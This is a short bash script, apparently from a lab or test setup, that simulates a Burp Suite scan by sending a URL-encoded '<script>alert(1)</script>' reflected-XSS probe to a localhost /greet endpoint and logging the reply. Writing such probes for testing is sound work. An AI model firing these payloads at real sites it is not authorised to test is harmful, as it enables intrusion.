#!/bin/bash

# Simulate Burp Suite discovery of reflected XSS by sending a crafted greet request
# Usage: ./burp_xss.sh PORT
# Example: ./burp_xss.sh 5010

PORT=${1}

if [ -z "$PORT" ]; then
  echo "Usage: $0 PORT"
  exit 1
fi

OUTDIR="$(dirname "$0")/output"
mkdir -p "$OUTDIR"
LOGFILE="$OUTDIR/burp_xss_${PORT}.log"

PAYLOAD="<script>alert(1)</script>"
ENC_PAYLOAD=$(python -c "import urllib.parse,sys; print(urllib.parse.quote(sys.argv[1]))" "$PAYLOAD")

echo "[*] Sending Burp-like XSS probe to http://localhost:${PORT}/greet?name=${ENC_PAYLOAD}" | tee -a "$LOGFILE"

curl -s "http://localhost:${PORT}/greet?name=${ENC_PAYLOAD}" -A "BurpSuite" >> "$LOGFILE" 2>&1

echo "[*] Done — output saved to $LOGFILE"
